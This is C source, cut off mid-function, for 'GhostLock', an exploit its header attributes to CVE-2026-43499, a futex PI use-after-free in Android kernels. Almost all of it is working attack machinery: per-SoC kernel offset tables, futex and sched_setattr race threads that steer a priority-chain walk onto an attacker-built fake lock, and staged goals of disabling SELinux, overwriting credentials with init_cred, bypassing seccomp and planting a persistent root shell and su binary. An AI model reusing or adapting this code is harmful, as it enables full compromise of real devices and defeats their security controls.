/*
 * GhostLock — CVE-2026-43499 futex PI UAF exploit
 *
 * W1: SELinux permissive -> W2: cred = init_cred -> W3: seccomp bypass ->
 * independent root shell: ksud late-load + module watch.
 */

#include "common.h"
#include "offsets.h"
#include <ctype.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <linux/perf_event.h>
#include <sys/socket.h>
#include <sys/un.h>
#include <poll.h>
#include <sys/file.h>
#include <sys/system_properties.h>
#include <sys/utsname.h>
#include <strings.h>

const struct kernel_offsets *active_offsets = NULL;

static char g_home_dir[256] = "/data/local/tmp";
static char g_root_script_path[300] = "/data/local/tmp/.ghostlock_root.sh";
static char g_ksu_log_path[320] = "/data/local/tmp/.ghostlock_ksu.log";
static char g_sock_path[320] = "/data/local/tmp/glroot.sock";
static char g_su_path[320]   = "/data/local/tmp/su";
static char g_info_path[320] = "/data/local/tmp/glroot.info";
static int gl_purge_artifacts(const char *dir);
static char g_pwned_path[320] = "/data/local/tmp/.gl_pwned";
static char g_hook_path[320] = "/data/local/tmp/glroot.hook.sh";

/* MTK / XRing / Tensor use different physical mappings from the Qualcomm default. */
enum soc_family {
  SOC_QCOM = 0,
  SOC_MTK,
  SOC_XRING,
  SOC_GOOGLE,
};

static enum soc_family detect_soc(void) {
  char buf[256];
  const char *keys[] = {"ro.soc.manufacturer", "ro.soc.model",
                        "ro.board.platform", NULL};
  for (int i = 0; keys[i]; i++) {
    if (__system_property_get(keys[i], buf) <= 0 || !buf[0]) {
      continue;
    }
    if (strncasecmp(buf, "google", 6) == 0 ||
        strncasecmp(buf, "tensor", 6) == 0 ||
        (i > 0 && (strncasecmp(buf, "gs", 2) == 0 ||
                   strncasecmp(buf, "zuma", 4) == 0))) {
      return SOC_GOOGLE;
    }
    if (strncasecmp(buf, "mediatek", 8) == 0 ||
        strncasecmp(buf, "mtk", 3) == 0 ||
        (i > 0 && strncasecmp(buf, "mt", 2) == 0)) {
      return SOC_MTK;
    }
  }
  for (int i = 0; keys[i]; i++) {
    if (__system_property_get(keys[i], buf) <= 0 || !buf[0]) {
      continue;
    }
    if (strncasecmp(buf, "xring", 5) == 0 ||
        (i > 0 && strncasecmp(buf, "o1", 2) == 0)) {
      return SOC_XRING;
    }
  }
  return SOC_QCOM;
}

/* Override target.h _OFF macros with dynamic offsets from offsets.h table */
#undef SELINUX_ENFORCING_OFF
#undef INIT_CRED_OFF
#undef INIT_TASK_OFF
#undef ROOT_TASK_GROUP_OFF
#undef SELINUX_BLOB_SIZES_OFF
#undef SECURITY_HOOK_HEADS_OFF
#undef SLIDE_NFULNL_LOGGER_OFF
#undef SLIDE_LOGGERS_0_1_OFF
#undef SLIDE_RANDOM_BOOT_ID_DATA_OFF
#undef SLIDE_SYSCTL_BOOTID_OFF

#define SELINUX_ENFORCING_OFF         active_offsets->off_selinux_enforcing
#define INIT_CRED_OFF                 active_offsets->off_init_cred
#define INIT_TASK_OFF                 active_offsets->off_init_task
#define ROOT_TASK_GROUP_OFF           active_offsets->off_root_task_group
#define SELINUX_BLOB_SIZES_OFF        active_offsets->off_selinux_blob_sizes
#define SECURITY_HOOK_HEADS_OFF       active_offsets->off_security_hook_heads
#define SLIDE_NFULNL_LOGGER_OFF       active_offsets->off_slide_nfulnl_logger
#define SLIDE_LOGGERS_0_1_OFF         active_offsets->off_slide_loggers_0_1
#define SLIDE_RANDOM_BOOT_ID_DATA_OFF active_offsets->off_slide_boot_id
#define SLIDE_SYSCTL_BOOTID_OFF       active_offsets->off_slide_boot_id

/* Override struct field offsets (task_struct, etc.) with per-device values */
#include "runtime_struct_offsets.h"
/* VR.ko anti-root fallback defines */
#ifndef VR_TAG_A_OFF
#define VR_TAG_A_OFF           0x06
#endif
#ifndef VR_TAG_B_OFF
#define VR_TAG_B_OFF           0x2c
#endif
#ifndef VR_SYSCALL_TP_FLAG
#define VR_SYSCALL_TP_FLAG     0x400ULL
#endif
#ifndef TASK_THREAD_INFO_FLAGS_OFF
#define TASK_THREAD_INFO_FLAGS_OFF 0x00
#endif
#include "offsets_json.h"

static struct kernel_offsets g_external_offsets;
static char g_external_release[192];

/* Entries carry a phys load address only when measured; otherwise MTK uses
 * the DRAM base, xring its constant, qcom its GKI version. */
static void publish_active_offsets(void) {
  g_init_cred_image = INIT_CRED;
  enum soc_family soc = detect_soc();
  const char *soc_name =
      soc == SOC_MTK ? "mtk"
      : soc == SOC_XRING ? "xring"
      : soc == SOC_GOOGLE ? "google/tensor"
                          : "qcom/other";
  if (active_offsets->kernel_phys_load) {
    p0_kernel_phys_load = active_offsets->kernel_phys_load;
  } else if (soc == SOC_GOOGLE) {
    p0_kernel_phys_load = KIMAGE_TEXT_BASE - MTK_VADDR_BASE;
    soc_name = "tensor";
  } else if (soc == SOC_MTK) {
    p0_kernel_phys_load = KIMAGE_TEXT_BASE - MTK_VADDR_BASE;
    soc_name = "mtk";
  } else if (soc == SOC_XRING) {
    p0_kernel_phys_load = XRING_KERNEL_PHYS_LOAD;
    soc_name = "xring";
  } else if (strncmp(active_offsets->uname_r, "6.12.", 5) == 0) {
    p0_kernel_phys_load = QC_GKI_6_12_PHYS_LOAD;
    soc_name = "qcom/6.12";
  }
  pr_info("soc: %s; kernel_phys_load=0x%llx\n",
          soc_name, (unsigned long long)p0_kernel_phys_load);
  pr_info("init_cred image=%016zx alias=%016zx\n",
          (size_t)g_init_cred_image, (size_t)data_addr(g_init_cred_image));
}

/* Import a matching entry from <home>/offsets.json; 
 * returns 0 and activates the external table on success. */
static int try_external_offsets(const char *release) {
  char path[320];
  snprintf(path, sizeof(path), "%s/offsets.json", g_home_dir);
  const struct kernel_offsets *builtin = NULL;
  for (int i = 0; known_offsets[i].uname_r; i++) {
    if (strcmp(release, known_offsets[i].uname_r) == 0) {
      builtin = &known_offsets[i];
      break;
    }
  }
  if (builtin) {
    g_external_offsets = *builtin;
  } else {
    memset(&g_external_offsets, 0, sizeof(g_external_offsets));
  }
  int rc = load_offsets_json(path, release, &g_external_offsets,
                             g_external_release, sizeof(g_external_release));
  if (rc == 0) {
    active_offsets = &g_external_offsets;
    pr_success("offsets imported from offsets.json: %s\n",
               active_offsets->uname_r);
  } else {
    pr_info("no external offsets match at %s\n", path);
  }
  return rc;
}
static int select_offsets(void) {
  struct utsname uts;
  if (uname(&uts) < 0) return -1;
  pr_info("kernel: %s\n", uts.release);
#ifdef TARGET_KERNEL_RELEASE
  if (strcmp(uts.release, TARGET_KERNEL_RELEASE) != 0) {
    pr_error("build requires kernel %s, got %s\n",
             TARGET_KERNEL_RELEASE, uts.release);
    return -1;
  }
#endif
  /* Imported offsets win over the built-in tables so refreshed values take
   * effect without rebuilding the app. */
  if (try_external_offsets(uts.release) == 0) {
    publish_active_offsets();
    return 0;
  }
  for (int i = 0; known_offsets[i].uname_r; i++) {
    if (strcmp(uts.release, known_offsets[i].uname_r) == 0) {
      active_offsets = &known_offsets[i];
      pr_success("offsets matched: %s\n", active_offsets->uname_r);
      publish_active_offsets();
      return 0;
    }
  }
  pr_error("no offsets for kernel: %s\n", uts.release);
  pr_error("add this kernel to offsets.h and rebuild, or import a matching "
           "offsets.json entry into %s\n",
           g_home_dir);
  return -1;
}

static struct timespec t0;
static void timer_reset(void) { clock_gettime(CLOCK_MONOTONIC, &t0); }
static double timer_ms(void) {
  struct timespec now;
  clock_gettime(CLOCK_MONOTONIC, &now);
  return (now.tv_sec - t0.tv_sec) * 1000.0 + (now.tv_nsec - t0.tv_nsec) / 1e6;
}
#define TIMER(label) do { \
    pr_info("[T+%.0fms] %s\n", timer_ms(), label); \
    log_sync(); \
  } while (0)

extern int pselect_custom_write;
extern uintptr_t pselect_custom_target;
extern int pselect_child_node;
void set_pselect_write_mode(uintptr_t target, int mode);
void clear_pselect_write(void);

uint32_t f_wait;
uint32_t f_pi_target;
uint32_t f_pi_chain;
atomic_int waiter_ready;
atomic_int waiter_waiting;
atomic_int owner_started;
atomic_int owner_chain_done;
atomic_int owner_stop;
atomic_int route_done;
atomic_int waiter_tid;
atomic_int punch_consume_go;
atomic_int punch_consume_stop;
atomic_int consumer_calls;
atomic_int consumer_success;
atomic_int consumer_inflight;
atomic_int consumer_release_ack;
/* Advances only AFTER this seq's sched_setattr() has returned.  inflight==0 on
 * its own is ambiguous -- it is also the stale value of the previous call --
 * so the route thread must wait on this to know the walk is really over. */
atomic_int consumer_done_seq;
atomic_int main_route_delay_usec;
/* Out-of-band result channel for the multicast stamp.  The waiter thread
 * cannot print anything between the stamping setsockopt() and the consumer's
 * PI walk (see the route comment), so it only stores the syscall result here
 * and the *consumer* thread -- whose kernel stack is a different one -- logs
 * it.  A truncated copy_from_user returns a positive byte count and zeroes the
 * tail, which is indistinguishable from "wrong offset" in the Oops alone. */
atomic_int route_stamp_ret;
atomic_int route_stamp_errno;
int memfd_leak;
uintptr_t g_leaked_current = 0;
/* The victim task_struct, published for helpers that run outside the W2
 * stage's scope (the second-write path in do_one_write()). */
static uintptr_t g_child_task = 0;

/* SIGUSR1 is the upstream route's way of kicking the waiter out of
 * FUTEX_WAIT_REQUEUE_PI once the CMP_REQUEUE_PI side has been DEADLK-rolled
 * back.  The handler body is deliberately empty: the signal only has to make
 * the futex return, and SA_RESTART must stay off so it really does. */
static volatile sig_atomic_t g_sigusr1_hits;
static void route_sigusr1_handler(int sig) { (void)sig; g_sigusr1_hits++; }

static void install_route_signal(void) {
  struct sigaction sa;
  memset(&sa, 0, sizeof(sa));
  sa.sa_handler = route_sigusr1_handler;
  sigemptyset(&sa.sa_mask);
  sa.sa_flags = 0; /* no SA_RESTART */
  if (sigaction(SIGUSR1, &sa, NULL) != 0)
    pr_warning("sigaction(SIGUSR1) failed errno=%d\n", errno);
}

void *waiter_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  /* The route needs this thread to be interruptible while it sleeps on
   * f_wait: after the requeue deadlocks and rolls back, nothing wakes it, so
   * the main thread tgkills it with SIGUSR1.  Blocked signals would swallow
   * that and leave the futex parked until the 1 s timeout. */
  sigset_t set;
  sigemptyset(&set);
  sigaddset(&set, SIGUSR1);
  pthread_sigmask(SIG_UNBLOCK, &set, NULL);
  int tid = (int)syscall(SYS_gettid);
  atomic_store(&waiter_tid, tid);
  pr_info("waiter thread tid=%d cpu=%d\n", tid, sched_getcpu());
  log_sync();
  if (futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0) != 0)
    pr_warning("waiter lock chain errno=%d\n", errno);
  atomic_store(&waiter_ready, 1);
  while (!atomic_load(&owner_started)) usleep(1000);
  struct timespec timeout;
  SYSCHK(clock_gettime(CLOCK_MONOTONIC, &timeout));
  timeout.tv_sec += ROUTE_WAIT_SECONDS;
  atomic_store(&waiter_waiting, 1);
  pr_info("waiter futex armed tid=%d cpu=%d wait_sec=%d\n", tid,
          sched_getcpu(), ROUTE_WAIT_SECONDS);
  log_sync();
  errno = 0;
  long fret = futex_op(&f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout,
                       &f_pi_target, 0);
  int ferr = errno;
  pr_info("waiter futex done tid=%d cpu=%d ret=%ld errno=%d sigusr1=%d\n",
          tid, sched_getcpu(), fret, ferr, (int)g_sigusr1_hits);
  log_sync();
  if (multicast_route_selected()) {
    do_multicast_fake_lock_route();
  } else if (tcp_route_selected()) {
    do_tcp_fake_lock_route();
  } else {
    do_pselect_fake_lock_route();
  }
  atomic_store(&route_done, 1);
  futex_op(&f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  while (!atomic_load(&owner_chain_done)) usleep(1000);
  return NULL;
}

void *owner_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  pr_info("owner thread tid=%d cpu=%d\n", (int)syscall(SYS_gettid),
          sched_getcpu());
  log_sync();
  long lock_target = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  if (lock_target != 0) pr_warning("owner lock target errno=%d\n", errno);
  while (!atomic_load(&waiter_ready)) usleep(1000);
  atomic_store(&owner_started, 1);
  errno = 0;
  long chain = futex_op(&f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
  pr_info("owner holding f_pi_target, chained on f_pi_chain ret=%ld errno=%d "
          "cpu=%d\n", chain, errno, sched_getcpu());
  log_sync();
  atomic_store(&owner_chain_done, 1);
  while (!atomic_load(&owner_stop)) sleep(1);
  if (lock_target == 0)
    futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
  return NULL;
}

void *consumer_thread(void *arg __attribute__((unused))) {
  disable_rseq_for_thread();
  /* Pin to a core DISTINCT from main. The wearable parks cores, so the mask
   * shifts; pin_to_core_other() re-samples the live active set and never falls
   * back onto main's core (which would recreate the same-core starvation that
   * left consumer_calls at 0). */
  int pinned = pin_to_core_pref(g_core_main, g_core_consumer);
  pr_info("consumer thread tid=%d cpu=%d (target=%d preferred=%d)\n",
          (int)syscall(SYS_gettid), sched_getcpu(), pinned, g_core_consumer);
  log_sync();
  int seen = 0;
  while (!atomic_load(&punch_consume_stop)) {
    int seq = atomic_load(&punch_consume_go);
    if (seq == 0 || seq == seen) {
      /* idle: if a park drifted us onto main's core, hop off it so the race
       * window can be observed on a separate core */
      if (sched_getcpu() == g_core_main)
        pin_to_core_pref(g_core_main, g_core_consumer);
      __asm__ volatile("yield" ::: "memory");
      continue;
    }
    seen = seq;
    int tid = atomic_load(&waiter_tid);
    int calls_this_seq = 0;
    while (!atomic_load(&punch_consume_stop) &&
           atomic_load(&punch_consume_go) == seq) {
      int delay_usec = atomic_load(&main_route_delay_usec);
      if (delay_usec > 0) usleep((useconds_t)delay_usec);
      for (int burst = 0; burst < PSELECT_CONSUMER_BURST_CALLS; burst++) {
        if (atomic_load(&punch_consume_stop) ||
            atomic_load(&punch_consume_go) != seq) break;
        atomic_fetch_add(&consumer_calls, 1);
        /* ---- THE WALK MUST BE ISSUED FROM THE CORE THE GEOMETRY WAS
         * MEASURED ON.  pin_to_core_pref() runs ONCE, when this thread
         * starts, and the idle branch below only re-pins when the consumer
         * drifts onto MAIN's core -- so a migration caused by an
         * intermediate park is never corrected and every later walk fires
         * from the wrong core.
         *
         * Measured on dace 2026-10-13 across four AFU shots (quoted in
         * kernelsnitch/utils.h): consumer on cpu1 -> every walk
         * (walk#1/#2/#3) won and the run reached session Magisk; consumer on
         * cpu2 -> rt_mutex_adjust_prio_chain+0x1b0 with x27 == 0, i.e. the
         * walk read a waiter->lock of 0.  The same signature is what kills
         * the deep walks today (walk#3 was 2/2 on 2026-10-13 and is 0/5
         * now).
         *
         * sched_getcpu() is a vDSO read (no syscall, no kernel stack entry),
         * so the common case costs nothing; only a deviation pays the
         * re-pin.  The delay it adds is harmless to the stamp: the route
         * thread is inside its restamp loop at this moment and re-writes the
         * frame every round, and the ack below is only published AFTER the
         * pin, so the route thread cannot mistake this pause for the walk. */
        if (sched_getcpu() != g_core_consumer) {
          int was = sched_getcpu();
          int re = pin_to_core_pref(g_core_main, g_core_consumer);
          pr_warning("consumer re-pinned before fire: cpu%d -> cpu%d "
                     "(wanted cpu%d, seq=%d)\n",
                     was, re, g_core_consumer, seq);
        }
        /* PUBLICATION ORDER MATTERS -- see tcp_wait_for_consumer_idle().
         * `inflight` must reach the route thread BEFORE the ack does.  With the
         * old order (ack first, then inflight=1) the route thread could observe
         * this call's fresh ack together with the PREVIOUS call's stale
         * inflight==0, conclude "the consumer is idle", and re-enter the kernel
         * (pr_info() + log_sync(), i.e. write()/fsync()) while this walk was
         * still dereferencing the stamp frame.  That kernel entry rewrites the
         * very stack words the stamp occupies: setsockopt()'s own frame holds
         * `optval` == the USER address of stamp[], so the walk then read a user
         * pointer as `lock->waiters.<...>` and took an unreadable-memory fault.
         * Observed signature (2026-10-03, run10/run11/bench):
         *   Unable to handle kernel read ... at virtual address 0000007ff9c02fbf
         *   pc : rt_mutex_adjust_prio_chain+0x4b8   x0 : 0000007ff9c02f87
         *   x27 : ffffff8047f64e80  (= our fake_lock, page + LOCK_OFF)
         * i.e. the page is ours, but the lock word read out of the stamp was
         * the in-flight syscall's buffer pointer. */
        atomic_store(&consumer_inflight, 1);
        atomic_store(&consumer_release_ack, seq);
        errno = 0;
        /* rotate the nice every call; (calls%19)+1 is what makes
         * sched_setattr succeed on 6.1 compact */
        int consumer_nice = (active_offsets && active_offsets->compact_waiter)
                                ? (calls_this_seq % 19) + 1
                                : PSELECT_CONSUMER_NICE;
        /* NOTHING may run between observing punch_consume_go and issuing the
         * sched_setattr.  The waiter's stamp lives at absolute stack depth
         * [Ein+0x250, Ein+0x358] on *the waiter's* stack and survives only as
         * long as the waiter itself does not re-enter the kernel.  A pre-walk
         * pr_info() here is a write(2) (~5-20us with the f2fs path) and a
         * log_sync() is an fsync(); together they stretched the stamp->walk
         * window into the millisecond range, wide enough for a timer tick to
         * preempt the spinning waiter and let do_el0_svc/__schedule frame down
         * past Ein+0x4b0 -- exactly where waiter+0x38 lives.  That is why the
         * walk kept reading stale kernel pointers instead of our fake_lock.
         * Log after the walk. */
        /* Announce the fire BEFORE the syscall.
         *
         * The consumer is the only caller of sched_setattr in the whole tree, so
         * every walk crash must belong to one -- but a run was measured where the
         * crashing tid appeared in NO log line and the route's ENTER was missing
         * too (2026-10-04 21:4x), leaving "which route fired this?" unanswerable.
         * One line here, mirrored straight to the log file, makes the crashed
         * consumer identifiable by tid/seq even when it dies inside the syscall. */
        pr_info("consumer FIRE seq=%d tid=%d self=%d cpu=%d calls_this=%d "
                "duty=%llu%% sc_ns=%llu sp_ns=%llu sc_n=%ld "
                "stamp_ret=%d stamp_errno=%d\n",
                seq, tid, (int)syscall(SYS_gettid), sched_getcpu(), calls_this_seq,
                ({ unsigned long long _t = gl_duty_sc_ns + gl_duty_sp_ns;
                   _t ? (gl_duty_sp_ns * 100ULL / _t) : 0; }),
                gl_duty_sc_ns, gl_duty_sp_ns, gl_duty_sc_n,
                atomic_load(&route_stamp_ret), atomic_load(&route_stamp_errno));
        /* Flush HERE, on the consumer, before sched_setattr() -- but ONLY under
         * GHOSTLOCK_DIAG, so the default path stays byte-identical to the
         * configuration that reaches `doors open`.
         *
         * Why it is gated: this line is the only witness for the run that dies
         * inside the walk (pr_info is buffered and log_sync() is deliberately
         * deferred until after the walk, so a panic takes the buffer with it --
         * measured 2026-10-14 15:12, shot dy2: the FIRE line vanished on exactly
         * the run we needed it from).  An fsync here is on the CONSUMER's stack,
         * so it cannot rewrite the waiter's frame the way the route thread's
         * would -- but it does delay the walk, and delaying the walk is a
         * behavioural change.  Until that is measured, it stays opt-in. */
        if (g_diag) log_sync();
        long sched_ret = sched_setattr_tid(tid, consumer_nice);
        int sched_errno = errno;
        if (calls_this_seq == 0 || (calls_this_seq % 16) == 0)
          pr_info("consumer seq=%d setattr done tid=%d nice=%d ret=%ld errno=%d "
                  "self=%d cpu=%d stamp_ret=%d stamp_errno=%d\n",
                  seq, tid, consumer_nice, sched_ret, sched_errno,
                  (int)syscall(SYS_gettid), sched_getcpu(),
                  atomic_load(&route_stamp_ret), atomic_load(&route_stamp_errno));
        if (sched_ret != 0) {
          struct timespec ft = {.tv_sec = 0, .tv_nsec = 50000000};
          if (calls_this_seq == 0)
            pr_info("consumer seq=%d fallback futex-lock\n", seq);
          long fret = futex_op(&f_pi_target, FUTEX_LOCK_PI, 0, &ft, NULL, 0);
          if (calls_this_seq == 0)
            pr_info("consumer seq=%d fallback futex ret=%ld\n", seq, fret);
          if (fret == 0) {
            futex_op(&f_pi_target, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
            sched_ret = 0;
          }
        }
        if (sched_ret == 0) atomic_fetch_add(&consumer_success, 1);
        /* done_seq BEFORE inflight: whoever sees inflight==0 with this seq's
         * done_seq also knows the walk (and the futex fallback) is over, so it
         * may safely re-enter the kernel. */
        atomic_store(&consumer_done_seq, seq);
        atomic_store(&consumer_inflight, 0);
        calls_this_seq++;
        if (calls_this_seq >= CONSUMER_MAX_CALLS) {
          atomic_store(&punch_consume_go, 0);
          break;
        }
      }
    }
  }
  return NULL;
}

void reset_main_route_state(void) {
  f_wait = 0; f_pi_target = 0; f_pi_chain = 0;
  atomic_store(&waiter_ready, 0); atomic_store(&waiter_waiting, 0);
  atomic_store(&owner_started, 0); atomic_store(&owner_chain_done, 0);
  atomic_store(&owner_stop, 0);
  atomic_store(&route_done, 0); atomic_store(&waiter_tid, 0);
  atomic_store(&punch_consume_go, 0); atomic_store(&punch_consume_stop, 0);
  atomic_store(&consumer_calls, 0); atomic_store(&consumer_success, 0);
  atomic_store(&consumer_inflight, 0);
  atomic_store(&consumer_release_ack, 0);
  atomic_store(&consumer_done_seq, 0);
  atomic_store(&main_route_delay_usec, PSELECT_ENTER_DELAY_USEC);
  route_last_step = 0; route_last_errno = 0;
}

/* read_enforce() is defined further down; the post-requeue checkpoint needs it
 * before that definition is reached. */
static int read_enforce(void);

/* Defined with the owner-pool machinery below; do_one_write() (above it) has to
 * be able to top the pool up for a walk whose owner would otherwise repeat. */
static void gl_build_owner_pool(void);

/* ===========================================================================
 * PAGE-OWNERSHIP WITNESS  (phase 1: read + verdict + LOG ONLY, never gates)
 * ===========================================================================
 * WHY: the dominant way a run dies is the +0x4b8 / +0x14b0 class -- the walk
 * lands on a "lock" that is not ours, so its rb_leftmost is a live mm_struct
 * field (a user address) or a kernel-stack pointer, and the kernel faults or
 * hits BUG_ON(w->lock != lock).  A reclaim that MISSED looks exactly like one
 * that hit; the difference only surfaces as that panic.  round114 section 10.1
 * called this out and proposed a witness.  It could not be built then because
 * there is no privileged process before W2 and /proc/kpageflags is 0400
 * (CAP_SYS_ADMIN only): verify_payload_page() (util.c:1707) has been printing
 * "needs root" in the app domain since it was written.
 *
 * WHAT CHANGED: the victim child's MAIN THREAD (the thread-group leader, tid ==
 * pid) really is uid 0 after W2 -- independently measured (`lead_uid=0`,
 * 2026-10-03 22:35).  So the read is available; it just cannot be done by the
 * parent (uid 10089) nor by a pthread of the child (a thread has its own cred),
 * which is why this forks a worker out of the ROOTED LEADER.
 *
 * CHANNEL: a MAP_SHARED anonymous page created in main() BEFORE the W2 fork.
 * The child is created with fork() (spawn_child, main.c:3193) with no exec, so
 * it and the worker it forks share this page.  Deliberately NOT a pipe or a
 * file: the child stops servicing its command pipe the moment it is rooted
 * (that failure is what made the W3 probe unsound), and file I/O here would
 * land in the route window.  Reading a shared word costs no syscall at all.
 *
 * The verdict is derived exactly as verify_payload_page() documents: a HIT is
 * KPF_COMPOUND_HEAD (bit 15) with neither KPF_SLAB (bit 7) nor KPF_BUDDY
 * (bit 10), evaluated at the requested pfn; a MISS is a live slab page or a
 * free/buddy page.  A WINDOW of -4..+6 entries is captured so an off-by-one in
 * the pfn arithmetic shows up as a shifted signature instead of a silent lie. */
#define WIT_WIN_N 11        /* pfn-4 .. pfn+6 */
/* Free-page counts by migrate type at low orders, read from
 * /proc/pagetypeinfo by the (root) worker.  kpageflags only says "BUDDY" for a
 * free page -- it CANNOT say which migratetype's free list it is on, and that
 * is the deciding variable for the reclaim (the skb frag allocations that
 * re-take the target block are MIGRATE_UNMOVABLE, so a block sitting on the
 * MOVABLE list is unreachable no matter how many sends we spend).  The ledger
 * (port-deviations, D1) says exactly this and marks it unprovable at BFU
 * without root -- this field is what makes it provable at run time.
 * Rows: 0=Unmovable 1=Movable 2=Reclaimable 3=other; columns = order 0..5. */
#define WIT_PT_ROWS 4
#define WIT_PT_COLS 6
struct gl_witness {
  volatile uint32_t seq;         /* parent bumps to request */
  volatile uint32_t ack;         /* worker bumps when the answer is in */
  volatile uint64_t base;        /* the page base asked about */
  volatile uint64_t flags[WIT_WIN_N];
  volatile uint32_t pt[WIT_PT_ROWS][WIT_PT_COLS];
  volatile int32_t  pt_ok;       /* 1 = pagetypeinfo parsed */
  volatile int32_t  pt_pageblock_order;
  volatile int32_t  ok;          /* 1 = the window was read */
  volatile int32_t  err;         /* errno of the open, if it failed */
  volatile int32_t  worker_pid;
};
static struct gl_witness *g_wit;

static void witness_init(void) {
  if (g_wit) return;
  void *m = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                 MAP_SHARED | MAP_ANONYMOUS, -1, 0);
  if (m == MAP_FAILED) {
    pr_warning("witness: mmap failed errno=%d; no page witness this run\n", errno);
    return;
  }
  g_wit = (struct gl_witness *)m;
  memset(m, 0, sizeof(struct gl_witness));
}

/* Ask the (rooted) child whether `base` is a page of ours.
 *
 * Returns 1 = HIT (this really is our reclaimed order-2 block), -1 = MISS
 * (a live slab page or a free/buddy page -- walking a lock inside it reads an
 * mm_struct field as rb_leftmost, which is the +0x4b8 fault), 0 = no verdict
 * (no worker yet, worker wedged, or kpageflags unreadable -- never treat this
 * as either answer). */
static int witness_check(uintptr_t base, const char *tag) {
  if (!g_wit) return 0;
  if (!g_wit->worker_pid) {
    pr_info("witness[%s]: no worker yet (child not rooted) -- page %016zx "
            "unverified\n", tag, (size_t)base);
    return 0;
  }
  g_wit->base = base;
  g_wit->ok = 0;
  g_wit->err = 0;
  __sync_synchronize();
  uint32_t want = ++g_wit->seq;
  for (int i = 0; i < 60; i++) {          /* up to ~600 ms */
    if (g_wit->ack == want) break;
    usleep(10000);
  }
  if (g_wit->ack != want) {
    pr_warning("witness[%s]: no answer within 600ms (worker busy/dead) -- "
               "page %016zx unverified\n", tag, (size_t)base);
    return 0;
  }
  if (!g_wit->ok) {
    pr_warning("witness[%s]: kpageflags read failed errno=%d -- page %016zx "
               "unverified\n", tag, g_wit->err, (size_t)base);
    return 0;
  }
  unsigned long long f = g_wit->flags[4];   /* d == 0 */
  int slab = (int)((f >> 7) & 1), buddy = (int)((f >> 10) & 1);
  int chead = (int)((f >> 15) & 1), nopage = (int)((f >> 20) & 1);
  unsigned long long pfn0 = ((unsigned long long)(base - DIRECT_MAP_BASE) >> 12)
                          + (unsigned long long)(P0_PHYS_OFFSET >> 12);
  int hit = (chead && !slab && !buddy && !nopage);
  const char *verdict = hit ? "HIT" :
                        (slab ? "MISS(slab)" :
                         (buddy ? "MISS(buddy)" :
                          (nopage ? "MISS(nopage)" : "MISS(no-chead)")));
  pr_info("witness[%s]: page=%016zx pfn=%llx flags=%016llx slab=%d buddy=%d "
          "chead=%d -> %s\n", tag, (size_t)base, pfn0, f, slab, buddy, chead,
          verdict);
  /* On a MISS, print the window compactly so a human can see WHAT was there.
   * Do NOT try to interpret it automatically: an earlier version flagged any
   * HIT shape a few pfns away as "pfn arithmetic suspects", which fires for
   * every neighbour of an order-2 block (16 KiB = 4 pages, so adjacent blocks
   * are compound heads too) -- a judge that is always true carries no
   * information, and this project has been burned by exactly that twice. */
  if (!hit) {
    char win[256];
    int off = 0;
    for (int d = -4; d <= 6; d++) {
      long long p = (long long)pfn0 + d;
      if (p < 0) continue;
      off += snprintf(win + off, sizeof win - (size_t)off, "%+d:%04llx ",
                      d, (unsigned long long)(g_wit->flags[d + 4] & 0xffff));
      if (off >= (int)sizeof win - 16) break;
    }
    pr_info("witness[%s]:   window %s(block=4 pages; neighbours are compound "
            "heads too)\n", tag, win);
  }
  /* Migratetype ground truth (root-only read, done by the worker).  This is the
   * variable the reclaim hinges on and kpageflags cannot express: a free page
   * says BUDDY with no indication of which free list holds it.  Order 2 is the
   * one that matters (MM_SLAB_ORDER=2); orders 0..1 are printed because the
   * order-2 pool is fed by coalescing them. */
  if (g_wit->pt_ok) {
    pr_info("witness[%s]:   pagetype pbo=%d ord2 Unm=%u Mov=%u Rec=%u CMA=%u "
            "| ord0/1 Unm=%u,%u Mov=%u,%u\n", tag, g_wit->pt_pageblock_order,
            g_wit->pt[0][2], g_wit->pt[1][2], g_wit->pt[2][2], g_wit->pt[3][2],
            g_wit->pt[0][0], g_wit->pt[0][1], g_wit->pt[1][0], g_wit->pt[1][1]);
  } else {
    pr_info("witness[%s]:   pagetype unreadable (worker could not parse "
            "/proc/pagetypeinfo)\n", tag);
  }
  log_sync();
  return hit ? 1 : -1;
}

/* Runs in a child forked out of the ROOTED leader: that is the only place with
 * CAP_SYS_ADMIN.  Syscall-light by design -- one pread per request, and a
 * 20 ms sleep in between so it never competes with the route for a core. */
/* Parse /proc/pagetypeinfo into g_wit->pt.  Runs in the ROOT worker; the parent
 * only reads the result from the shared page.  Straight-line, best effort: a
 * parse miss leaves pt_ok = 0 and the parent says so instead of inventing
 * numbers. */
static void witness_read_pagetypeinfo(void) {
  g_wit->pt_ok = 0;
  g_wit->pt_pageblock_order = -1;
  for (int r = 0; r < WIT_PT_ROWS; r++)
    for (int c = 0; c < WIT_PT_COLS; c++) g_wit->pt[r][c] = 0;
  int fd = open("/proc/pagetypeinfo", O_RDONLY);
  if (fd < 0) return;
  static char buf[12288];
  ssize_t n = read(fd, buf, sizeof buf - 1);
  close(fd);
  if (n <= 0) return;
  buf[n] = 0;
  const char *pbo = strstr(buf, "Page block order:");
  g_wit->pt_pageblock_order = pbo ? atoi(pbo + 17) : -1;
  const char *want[WIT_PT_ROWS] = {"Unmovable", "Movable", "Reclaimable", "CMA"};
  for (int r = 0; r < WIT_PT_ROWS; r++) {
    const char *p = buf;
    while ((p = strstr(p, "type")) != NULL) {
      const char *eol = strchr(p, '\n');
      if (!eol) break;
      const char *name = p + 4;
      /* "Movable" is a substring of "Unmovable"; the blocks table lists every
       * name on one line -- skip both. */
      if (strstr(p, "Number of blocks")) { p = eol; continue; }
      if (r == 1 && strstr(name, "Unmovable")) { p = eol; continue; }
      const char *hit = strstr(name, want[r]);
      if (hit && hit < eol) {
        const char *q = hit + strlen(want[r]);
        for (int c = 0; c < WIT_PT_COLS && q < eol; c++) {
          while (q < eol && (*q == ' ' || *q == '\t')) q++;
          if (q >= eol || *q < '0' || *q > '9') break;
